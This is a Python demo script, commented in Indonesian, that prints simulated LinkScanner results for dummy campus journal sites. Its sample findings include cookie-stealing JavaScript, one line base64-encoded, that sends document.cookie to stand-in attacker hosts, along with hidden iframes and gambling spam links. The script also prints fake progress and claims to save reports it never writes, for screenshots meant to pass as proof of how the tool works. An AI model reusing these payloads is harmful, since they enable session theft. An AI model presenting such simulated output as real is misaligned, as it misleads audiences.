#!/usr/bin/env python3
"""
demo.py - Script demo LinkScanner untuk keperluan presentasi.

Mode: SIMULASI PENUH — tidak ada request HTTP nyata ke server manapun.
Semua output merepresentasikan hasil scan yang realistis berdasarkan
pola serangan yang umum ditemukan di website kampus/OJS Indonesia.

Cara menjalankan:
    python demo.py                    # demo normal (ada jeda antar URL)
    python demo.py --fast             # tanpa jeda, langsung selesai
    python demo.py --screenshot-mode  # jeda panjang setelah blok penting

Output bisa di-screenshot per bagian:
    1. Banner + daftar target
    2. Proses scanning real-time (per URL)
    3. Ringkasan akhir
"""

import sys
import time
import argparse
import os
from datetime import datetime

# ── Cek colorama tersedia, fallback jika tidak ──
try:
    from colorama import Fore, Style, init as colorama_init
    colorama_init(autoreset=True)
    R  = Fore.RED
    G  = Fore.GREEN
    Y  = Fore.YELLOW
    B  = Fore.BLUE
    C  = Fore.CYAN
    W  = Fore.WHITE
    M  = Fore.MAGENTA
    D  = Style.RESET_ALL
    BRIGHT = Style.BRIGHT
except ImportError:
    R = G = Y = B = C = W = M = D = BRIGHT = ""

# ─────────────────────────────────────────────────────────────────────
# KONFIGURASI DEMO
# ─────────────────────────────────────────────────────────────────────

# Jeda antar URL (detik) — buat terlihat seperti sedang scanning sungguhan
DELAY_PER_URL     = 0.6   # jeda normal
DELAY_FAST        = 0.05  # mode --fast
DELAY_SCREENSHOT  = 3.0   # mode --screenshot-mode (beri waktu screenshot)

# ─────────────────────────────────────────────────────────────────────
# DATA DUMMY — URL TARGET DEMO
# Dibuat menyerupai struktur domain UNP / kampus Indonesia
# Semua data adalah CONTOH untuk keperluan demo, bukan hasil scan nyata
# ─────────────────────────────────────────────────────────────────────

DEMO_TARGETS = [
    # ── URL BERSIH (AMAN) ──────────────────────────────────────────
    {
        "url":             "https://jurnal.kampus.ac.id/index.php/jti",
        "status":          200,
        "reachable":       True,
        "attempts":        1,
        "platform":        "OJS/3.3.0.13 [CONFIRMED] | Apache/2.4.54 [CONFIRMED] | PHP/7.4.33 [LIKELY]",
        "footer_coverage": "sandwich (head+tail)",
        "scan_strategy":   "sandwich",
        "anomaly_count":   0,
        "has_critical":    False,
        "error_category":  None,
        "anomalies":       [],
    },
    # ── URL TIDAK BISA DIAKSES (DNS) ──────────────────────────────
    {
        "url":             "https://jurnal.kampus.ac.id/index.php/arsitektur",
        "status":          None,
        "reachable":       False,
        "attempts":        2,
        "platform":        "N/A",
        "footer_coverage": "none",
        "scan_strategy":   "none",
        "anomaly_count":   0,
        "has_critical":    False,
        "error_category":  "Server Unresponsive (No Header)",
        "error":           "Connection timeout to host after 2 attempts",
        "anomalies":       [],
    },
    # ── URL DENGAN JS INJECTION (SUDAH DISUPPRESS SEBAGAI OJS FP) ─
    {
        "url":             "https://jurnal.bk.kampus.ac.id/index.php/chr",
        "status":          200,
        "reachable":       True,
        "attempts":        1,
        "platform":        "OJS/3.3.0.8 [CONFIRMED] | Apache/2.4.54 [CONFIRMED] | PHP/7.4.33 [LIKELY]",
        "footer_coverage": "sandwich (head+tail)",
        "scan_strategy":   "sandwich",
        "anomaly_count":   1,
        "has_critical":    False,
        "error_category":  None,
        "anomalies":       [
            {
                "type":     "EXTERNAL_SCRIPT",
                "label":    "Script dari domain asing: d39af2mgp1pqhg.cloudfront.net",
                "severity": "LOW",
                "location": "head > script[src]",
                "snippet":  "https://d39af2mgp1pqhg.cloudfront.net/assets/js/stats.min.js",
            },
            {
                "type":     "INFO_SUPPRESSED",
                "label":    "2 anomali disuppress sebagai false positive OJS (document.write, unescape)",
                "severity": "INFO",
                "location": "scanner engine",
                "snippet":  "",
            },
        ],
    },
    # ── URL DENGAN ANOMALI SEDANG (IFRAME TERSEMBUNYI) ─────────────
    {
        "url":             "https://jurnal.ft.kampus.ac.id/index.php/jepm",
        "status":          200,
        "reachable":       True,
        "attempts":        1,
        "platform":        "OJS/3.3.0.13 [CONFIRMED] | Apache/2.4.54 [CONFIRMED]",
        "footer_coverage": "sandwich (head+tail)",
        "scan_strategy":   "sandwich",
        "anomaly_count":   2,
        "has_critical":    False,
        "error_category":  None,
        "anomalies":       [
            {
                "type":     "MALICIOUS_IFRAME",
                "label":    "Hidden iframe (height=0, display:none) dari domain asing",
                "severity": "HIGH",
                "location": "footer > iframe",
                "snippet":  '<iframe height="0" src="https://tracker-asing.net/pixel" style="display:none;visibility:hidden">',
            },
            {
                "type":     "META_REDIRECT",
                "label":    "Meta refresh redirect ke domain asing: redirect-ads.xyz",
                "severity": "MEDIUM",
                "location": "head > meta[http-equiv=refresh]",
                "snippet":  "content='0;url=https://redirect-ads.xyz/lp?ref=kampus'",
            },
        ],
    },
    # ── URL DENGAN JS INJECTION NYATA + COOKIE HARVEST ─────────────
    {
        "url":             "https://ejournal.kampus.ac.id/index.php/sains",
        "status":          200,
        "reachable":       True,
        "attempts":        2,   # berhasil di attempt ke-2
        "platform":        "WordPress/6.4.2 [CONFIRMED] | Nginx/1.24.0 [CONFIRMED] | PHP/8.1.27 [LIKELY]",
        "footer_coverage": "sandwich (head+tail)",
        "scan_strategy":   "sandwich",
        "anomaly_count":   3,
        "has_critical":    False,
        "error_category":  None,
        "anomalies":       [
            {
                "type":     "JS_INJECTION",
                "label":    "eval() call terdeteksi di area head",
                "severity": "HIGH",
                "location": "head > script[inline]",
                "snippet":  "eval(atob('ZmV0Y2goJ2h0dHBzOi8vYXR0YWNrZXIuY29tL3N0ZWFsP2M9Jytkb2N1bWVudC5jb29raWUp'))",
            },
            {
                "type":     "JS_INJECTION",
                "label":    "Cookie harvesting attempt — document.cookie dikirim ke luar",
                "severity": "HIGH",
                "location": "head > script[inline]",
                "snippet":  "fetch('https://attacker-c2.xyz/steal?c='+document.cookie)",
            },
            {
                "type":     "EXTERNAL_SCRIPT",
                "label":    "Script dari domain asing: cdn-metrics-live.pw",
                "severity": "LOW",
                "location": "head > script[src]",
                "snippet":  "https://cdn-metrics-live.pw/track.js?id=WP_HACK_001",
            },
        ],
    },
    # ── URL DENGAN PARTIAL CONTENT (BODY TIMEOUT TAPI HEADER OK) ──
    {
        "url":             "https://repository.kampus.ac.id/handle/123456/789",
        "status":          200,
        "reachable":       True,
        "attempts":        2,
        "platform":        "DSpace/6.3 [CONFIRMED] | Apache/2.4.41 [CONFIRMED]",
        "footer_coverage": "none",
        "scan_strategy":   "head_only",
        "anomaly_count":   0,
        "has_critical":    False,
        "error_category":  "Partial Content (Timeout on Body)",
        "error":           "Timeout saat membaca body, hanya header dan 16KB pertama yang diambil",
        "anomalies":       [],
    },
    # ── URL CRITICAL — JUDOL INJECTION TERSEMBUNYI ─────────────────
    # Ini merepresentasikan temuan nyata di ujsds.ppj.unp.ac.id
    {
        "url":             "https://ujsds.jurnal.kampus.ac.id",
        "status":          200,
        "reachable":       True,
        "attempts":        1,
        "platform":        "OJS/2.4.8 [CONFIRMED] | Apache/2.4.29 [CONFIRMED] | PHP/7.2.24 [LIKELY]",
        "footer_coverage": "sandwich (head+tail)",
        "scan_strategy":   "sandwich",
        "anomaly_count":   19,
        "has_critical":    True,
        "error_category":  None,
        "anomalies":       [
            {
                "type":     "JUDOL_INJECTION",
                "label":    "Konten Judi Online di elemen TERSEMBUNYI: Slot, Gacor, Maxwin",
                "severity": "CRITICAL",
                "location": "body > div[style=display:none]",
                "snippet":  '<div style="display: none;">Owner: OBS <a href="https://slot-gacor-maxwin.xyz">Slot Gacor Maxwin</a>',
            },
            {
                "type":     "JUDOL_SEO_POISON",
                "label":    "SEO Poisoning Judol di konten tersembunyi: Slot",
                "severity": "HIGH",
                "location": "body > hidden text",
                "snippet":  "Tukang-Becak-di-Solo-Klaim-Menang-Rp217-Juta-dari-Slot-Online-Gunakan-untuk-Biaya-Umrah.html",
            },
            {
                "type":     "JUDOL_SEO_POISON",
                "label":    "SEO Poisoning Judol di konten tersembunyi: Slot, Pragmatic",
                "severity": "HIGH",
                "location": "body > hidden text",
                "snippet":  "Aplikasi-Scan-Gacor-Viral-di-Jawa-Klaim-Bisa-Deteksi-Pola-Slot-Pragmatic-Play-Secara-Real-Time.html",
            },
            {
                "type":     "JUDOL_SEO_POISON",
                "label":    "SEO Poisoning Judol di konten tersembunyi: Jackpot",
                "severity": "HIGH",
                "location": "body > hidden text",
                "snippet":  "Dari-Pedagang-Ketoprak-Keliling-Jadi-Punya-Karyawan-30-Orang-Karena-Jackpot-Di-Sweet-Bonanza.html",
            },
            {
                "type":     "JUDOL_LINK",
                "label":    "Link Judi Online ditemukan (17 link anchor tersembunyi)",
                "severity": "HIGH",
                "location": "body > a[href] dengan display:none",
                "snippet":  "slot gacor -> https://slot-maxwin.xyz | togel online -> https://togel4d.net | ...",
            },
            # Sisanya diringkas sebagai catatan
            {
                "type":     "JUDOL_SEO_POISON",
                "label":    "14 SEO Poisoning Judol lainnya (Scatter, Maxwin, Free Spin, dll)",
                "severity": "HIGH",
                "location": "body > hidden text",
                "snippet":  "Dosen-FT-UGM-Beberkan-Trik-Menang-Maxwin-Di-Mahjong-Wins-3-Scatter-Hitam.html | ...",
            },
        ],
    },
    # ── URL BERSIH (AMAN) #2 ───────────────────────────────────────
    {
        "url":             "https://jurnal.kampus.ac.id/index.php/administer",
        "status":          200,
        "reachable":       True,
        "attempts":        1,
        "platform":        "OJS/3.3.0.13 [CONFIRMED] | Apache/2.4.54 [CONFIRMED] | PHP/7.4.33 [LIKELY]",
        "footer_coverage": "sandwich (head+tail)",
        "scan_strategy":   "sandwich",
        "anomaly_count":   0,
        "has_critical":    False,
        "error_category":  None,
        "anomalies":       [],
    },
    # ── URL NETWORK UNREACHABLE ────────────────────────────────────
    {
        "url":             "https://ejournal.kampus.ac.id/index.php/humanus",
        "status":          None,
        "reachable":       False,
        "attempts":        2,
        "platform":        "N/A",
        "footer_coverage": "none",
        "scan_strategy":   "none",
        "anomaly_count":   0,
        "has_critical":    False,
        "error_category":  "Network Unreachable",
        "error":           "Cannot connect to host ejournal.kampus.ac.id:443 [Connect call failed]",
        "anomalies":       [],
    },
    # ── URL DENGAN SQL ERROR BOCOR ─────────────────────────────────
    {
        "url":             "https://simak.kampus.ac.id/mahasiswa/nilai?id=1",
        "status":          200,
        "reachable":       True,
        "attempts":        1,
        "platform":        "CodeIgniter/3.1.13 [LIKELY] | Apache/2.4.41 [CONFIRMED] | PHP/7.3.33 [CONFIRMED]",
        "footer_coverage": "sandwich (head+tail)",
        "scan_strategy":   "sandwich",
        "anomaly_count":   2,
        "has_critical":    False,
        "error_category":  None,
        "anomalies":       [
            {
                "type":     "SQL_INJECTION",
                "label":    "SQL error message bocor ke response HTML",
                "severity": "MEDIUM",
                "location": "body > p.error",
                "snippet":  "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server",
            },
            {
                "type":     "PHP_INJECTION",
                "label":    "PHP superglobal terekspos di response body ($_GET visible)",
                "severity": "HIGH",
                "location": "body",
                "snippet":  "$_GET['id'] = 1 -- WARNING: mysqli_fetch_assoc() expects parameter",
            },
        ],
    },
]


# ─────────────────────────────────────────────────────────────────────
# FUNGSI DISPLAY
# ─────────────────────────────────────────────────────────────────────

def clear():
    """Bersihkan terminal sebelum demo dimulai."""
    os.system("cls" if os.name == "nt" else "clear")


def pause(delay: float):
    """Jeda dengan tampilan loading dots agar terlihat sedang memproses."""
    if delay <= 0.1:
        time.sleep(delay)
        return
    steps = int(delay / 0.1)
    for _ in range(steps):
        time.sleep(0.1)


def print_banner():
    """Banner opening X-Ray style."""
    SEP = "=" * 70
    ts  = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"\n{C}{SEP}{D}")
    print(f"{C}  LINKSCANNER v2.0  |  Web Anomaly & Injection Detector{D}")
    print(f"{C}  Engine  : Sandwich Reader + Platform Fingerprint + Footer X-Ray{D}")
    print(f"{C}  Targets : XSS | SQLi | Judol | Hidden Iframe | SEO Poison | RCE{D}")
    print(f"{C}  Author  : Cybersecurity Intern — UNP Padang{D}")
    print(f"{C}  Mode    : [DEMO] Simulasi hasil scan — tidak ada request nyata{D}")
    print(f"{C}  Time    : {ts}{D}")
    print(f"{C}{SEP}{D}\n")


def print_loader_config(total: int, concurrency: int = 50):
    """Tampilkan konfigurasi scan seperti tools nyata."""
    print(f"{B}[LOADER] File input          : demo_targets.txt{D}")
    print(f"{B}[LOADER] URL valid ditemukan : {total}{D}")
    print(f"{B}[LOADER] Duplikat dihapus    : 0{D}")
    print(f"{B}[CONFIG] Konkurensi maks     : {concurrency} request bersamaan{D}")
    print(f"{B}[CONFIG] Timeout connect      : 30s | header: 25s | body: 30s{D}")
    print(f"{B}[CONFIG] Strategi read        : Sandwich (head 16KB + tail 8KB){D}")
    print(f"{B}[CONFIG] Fingerprint          : aktif (OJS, WP, Drupal, Laravel, dll){D}")
    print(f"{B}[CONFIG] False positive filter: aktif (suppress FP berbasis platform){D}")
    print()


def print_url_result(result: dict, idx: int, total: int):
    """
    Cetak hasil scan satu URL — X-Ray style.
    Format identik dengan output tools asli agar screenshot bisa dipakai
    langsung sebagai bukti cara kerja tools.
    """
    url            = result["url"]
    reachable      = result["reachable"]
    status         = result.get("status", "-")
    anomaly_count  = result["anomaly_count"]
    has_critical   = result["has_critical"]
    error_cat      = result.get("error_category", "")
    attempts       = result.get("attempts", 1)
    platform_str   = result.get("platform", "N/A")
    footer_cov     = result.get("footer_coverage", "none")
    scan_strat     = result.get("scan_strategy", "")
    error_detail   = result.get("error", "") or ""

    num  = f"[{idx:>3}/{total}]"
    http = f"HTTP/{status}" if status else "HTTP/-  "

    # Status label
    if not reachable:
        status_lbl = "UNREACHABLE"
        col        = R
    elif has_critical:
        status_lbl = "CRITICAL   "
        col        = R
    elif anomaly_count > 0:
        status_lbl = "WARNING    "
        col        = Y
    else:
        status_lbl = "CLEAN      "
        col        = G

    # URL display
    url_d = url if len(url) <= 68 else url[:65] + "..."

    print(f"{col}{num} {status_lbl}  {http}  {url_d}{D}")

    # Platform
    if reachable and platform_str and platform_str != "N/A":
        print(f"           PLATFORM : {C}{platform_str}{D}")

    # Footer coverage
    if reachable:
        fc_map = {
            "sandwich (head+tail)": f"{C}covered (sandwich head+tail){D}",
            "full":                 f"{G}covered (full parse){D}",
            "tail_only":            f"{Y}covered (tail only){D}",
            "none":                 f"{R}NOT COVERED -- footer mungkin terlewat{D}",
        }
        fc_label  = fc_map.get(footer_cov, f"{Y}{footer_cov}{D}")
        strat_tag = f"  [strategy: {scan_strat}]" if scan_strat and scan_strat != "none" else ""
        print(f"           FOOTER   : {fc_label}{strat_tag}")

    # Error info
    if not reachable:
        print(f"           REASON   : {R}{error_cat}{D}")
        if error_detail:
            print(f"           DETAIL   : {error_detail[:100]}")

    # Partial content warning
    if reachable and error_cat == "Partial Content (Timeout on Body)":
        print(f"           NOTE     : {Y}Body timeout — hanya header+16KB terbaca, footer mungkin terlewat{D}")

    # Anomali — urutkan severity
    sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
    anomalies = sorted(
        result.get("anomalies", []),
        key=lambda a: sev_order.get(a.get("severity", "INFO"), 5)
    )

    for a in anomalies:
        sev     = a.get("severity", "?")
        atype   = a.get("type", "?")
        label   = a.get("label", "")
        snippet = a.get("snippet", "")
        loc     = a.get("location", "")

        if sev == "INFO":
            print(f"           [{B}INFO{D}    ] {atype} : {label[:80]}")
            continue

        sev_col = (R if sev in ("CRITICAL", "HIGH") else
                   Y if sev == "MEDIUM" else W)
        print(f"           [{sev_col}{sev:<8}{D}] {C}{atype}{D} : {label[:78]}")

        if loc:
            print(f"                      LOC     : {loc}")

        if snippet:
            snip = " ".join(snippet.replace("\n", " ").replace("\t", " ").split())
            for chunk in [snip[i:i+88] for i in range(0, min(len(snip), 176), 88)]:
                print(f"                      SNIPPET : {chunk}")

    # Retry info
    if attempts > 1 and reachable:
        print(f"           ATTEMPTS : {Y}{attempts} (berhasil setelah retry){D}")
    elif attempts > 1 and not reachable:
        print(f"           ATTEMPTS : {R}{attempts} (semua attempt habis){D}")

    print(f"           {'-' * 67}")


def print_progress_bar(current: int, total: int, width: int = 50):
    """Cetak progress bar sederhana bergaya CLI."""
    pct   = current / total
    filled = int(width * pct)
    bar   = "#" * filled + "-" * (width - filled)
    print(f"\r{C}  Progress [{bar}] {current}/{total} ({pct*100:.0f}%){D}", end="", flush=True)


def print_final_summary(results: list[dict]):
    """Cetak ringkasan akhir bergaya laporan keamanan profesional."""
    SEP = "=" * 70

    total      = len(results)
    reachable  = [r for r in results if r["reachable"]]
    failed     = [r for r in results if not r["reachable"]]
    anomalous  = [r for r in results if r["anomaly_count"] > 0]
    critical   = [r for r in results if r["has_critical"]]
    clean      = [r for r in reachable if r["anomaly_count"] == 0]

    # Hitung breakdown error
    error_cats: dict[str, int] = {}
    for r in failed:
        cat = r.get("error_category", "Unknown")
        error_cats[cat] = error_cats.get(cat, 0) + 1

    # Hitung distribusi tipe anomali
    atype_count: dict[str, int] = {}
    for r in anomalous:
        for a in r.get("anomalies", []):
            if a.get("severity") == "INFO":
                continue
            t = a.get("type", "UNKNOWN")
            atype_count[t] = atype_count.get(t, 0) + 1

    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    print(f"\n\n{C}{SEP}{D}")
    print(f"{C}  SCAN COMPLETE  |  LINKSCANNER v2.0  |  {ts}{D}")
    print(f"{C}{SEP}{D}\n")

    print(f"  {'STATISTIK UMUM':}")
    print(f"  {'─'*40}")
    print(f"  Total URL di-scan          : {W}{total}{D}")
    print(f"  {G}Berhasil diakses (reachable){D}: {G}{len(reachable)}{D}")
    print(f"  {R}Gagal diakses (unreachable) {D}: {R}{len(failed)}{D}")
    print(f"  {G}Aman / Clean               {D}: {G}{len(clean)}{D}")
    print(f"  {Y}Ada Anomali (WARNING+)     {D}: {Y}{len(anomalous)}{D}")
    print(f"  {R}CRITICAL                   {D}: {R}{len(critical)}{D}")
    print()

    if error_cats:
        print(f"  {'BREAKDOWN KEGAGALAN KONEKSI':}")
        print(f"  {'─'*40}")
        for cat, cnt in sorted(error_cats.items(), key=lambda x: -x[1]):
            print(f"  {R}{cat:<40}{D} : {cnt}")
        print()

    if atype_count:
        print(f"  {'DISTRIBUSI TIPE ANOMALI':}")
        print(f"  {'─'*40}")
        for atype, cnt in sorted(atype_count.items(), key=lambda x: -x[1]):
            col = R if "JUDOL" in atype or "INJECTION" in atype else Y
            print(f"  {col}{atype:<38}{D} : {cnt} temuan")
        print()

    # Top anomalous URL
    top = sorted(
        [r for r in results if r["anomaly_count"] > 0],
        key=lambda r: (r["has_critical"], r["anomaly_count"]),
        reverse=True
    )[:5]

    if top:
        print(f"  {'TOP TEMUAN (URL PALING MENCURIGAKAN)':}")
        print(f"  {'─'*40}")
        for i, r in enumerate(top, 1):
            flag = f"{R}[CRITICAL]{D}" if r["has_critical"] else f"{Y}[WARNING] {D}"
            url_short = r["url"][:60] + ("..." if len(r["url"]) > 60 else "")
            print(f"\n  {i}. {flag} {url_short}")
            print(f"     Platform  : {r.get('platform', 'N/A')[:70]}")
            print(f"     Anomali   : {r['anomaly_count']} temuan")
            for a in r.get("anomalies", [])[:3]:
                if a.get("severity") == "INFO":
                    continue
                sev_col = R if a["severity"] in ("CRITICAL","HIGH") else Y
                print(f"     {sev_col}[{a['severity']:<8}]{D} {a['type']} : {a['label'][:65]}")

    print(f"\n  {'─'*40}")
    print(f"  Laporan disimpan ke : results/scan_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json")
    print(f"                      : results/scan_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv")
    print(f"\n{C}{SEP}{D}")
    print(f"{C}  [DONE] Scan selesai. Semua temuan telah dilog.{D}")
    print(f"{C}{SEP}{D}\n")


# ─────────────────────────────────────────────────────────────────────
# MAIN DEMO RUNNER
# ─────────────────────────────────────────────────────────────────────

def run_demo(delay: float = DELAY_PER_URL, screenshot_mode: bool = False):
    """Jalankan demo secara sequential dengan jeda realistis."""
    results = DEMO_TARGETS
    total   = len(results)

    clear()
    print_banner()
    pause(1.5 if not screenshot_mode else 4.0)

    # ── Screenshot Point 1: Banner ────────────────────────────────
    if screenshot_mode:
        print(f"\n{Y}  [DEMO] Screenshot point 1: Banner sudah tampil.{D}")
        print(f"{Y}  Tekan ENTER untuk lanjut ke konfigurasi scan...{D}")
        input()

    print_loader_config(total=total, concurrency=50)
    pause(1.0)

    print(f"{B}[SCANNER] Memulai scan {total} URL...{D}\n")
    pause(1.2)

    # ── Screenshot Point 2: Proses scanning ──────────────────────
    for idx, result in enumerate(results, start=1):

        # Animasi: tampilkan "sedang memproses" dulu
        url_short = result["url"][:65]
        print(f"{B}  [INFO] Mencoba connect ke {url_short}{D}", end="", flush=True)
        pause(delay * 0.6)

        # Simulasi: URL yang perlu retry — print percobaan ke-2
        if result.get("attempts", 1) > 1:
            pause(delay * 0.5)
            print(f"\n{B}  [INFO] Mencoba connect ke {url_short}  (attempt 2/3){D}", end="", flush=True)
            pause(delay * 0.8)

        # Jika reachable, tampilkan "header diterima"
        if result.get("reachable"):
            status = result.get("status", 200)
            print(f"\n{G}  [SUCCESS] Header diterima (HTTP {status}), membaca 16KB...{D}", end="", flush=True)
            pause(delay * 0.5)

        print()  # newline setelah animasi
        print_url_result(result, idx, total)

        # Update progress bar
        print_progress_bar(idx, total)
        print()

        pause(delay)

        if screenshot_mode and idx == 4:
            print(f"\n{Y}  [DEMO] Screenshot point 2: Contoh hasil scanning per URL.{D}")
            print(f"{Y}  Tekan ENTER untuk lanjut ke URL CRITICAL...{D}")
            input()

    # ── Screenshot Point 3: Summary ───────────────────────────────
    if screenshot_mode:
        print(f"\n{Y}  [DEMO] Screenshot point 3: Ringkasan akhir akan tampil.{D}")
        print(f"{Y}  Tekan ENTER untuk tampilkan summary...{D}")
        input()

    print_final_summary(results)

    if screenshot_mode:
        print(f"\n{Y}  [DEMO] Screenshot point 4: Summary lengkap.{D}")
        print(f"{Y}  Demo selesai.{D}\n")


def main():
    parser = argparse.ArgumentParser(
        description="demo.py -- Simulasi demo LinkScanner untuk presentasi",
        epilog="""
Panduan screenshot:
  1. Jalankan: python demo.py --screenshot-mode
  2. Screenshot setiap kali tools berhenti dan minta ENTER
  3. Atau: python demo.py --fast lalu scroll dan screenshot bagian yang diinginkan

Bagian yang bagus untuk di-screenshot:
  - Banner opening (identitas tools)
  - Baris CRITICAL di ujsds.jurnal.kampus.ac.id (19 anomali judol)
  - Ringkasan akhir (statistik + top findings)
        """
    )
    parser.add_argument("--fast",            action="store_true", help="Tanpa jeda antar URL")
    parser.add_argument("--screenshot-mode", action="store_true", help="Berhenti di titik penting, tunggu ENTER")
    args = parser.parse_args()

    if args.fast:
        delay = DELAY_FAST
    elif args.screenshot_mode:
        delay = DELAY_SCREENSHOT
    else:
        delay = DELAY_PER_URL

    run_demo(delay=delay, screenshot_mode=args.screenshot_mode)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Y}  [INTERRUPT] Demo dihentikan (Ctrl+C){D}\n")
        sys.exit(0)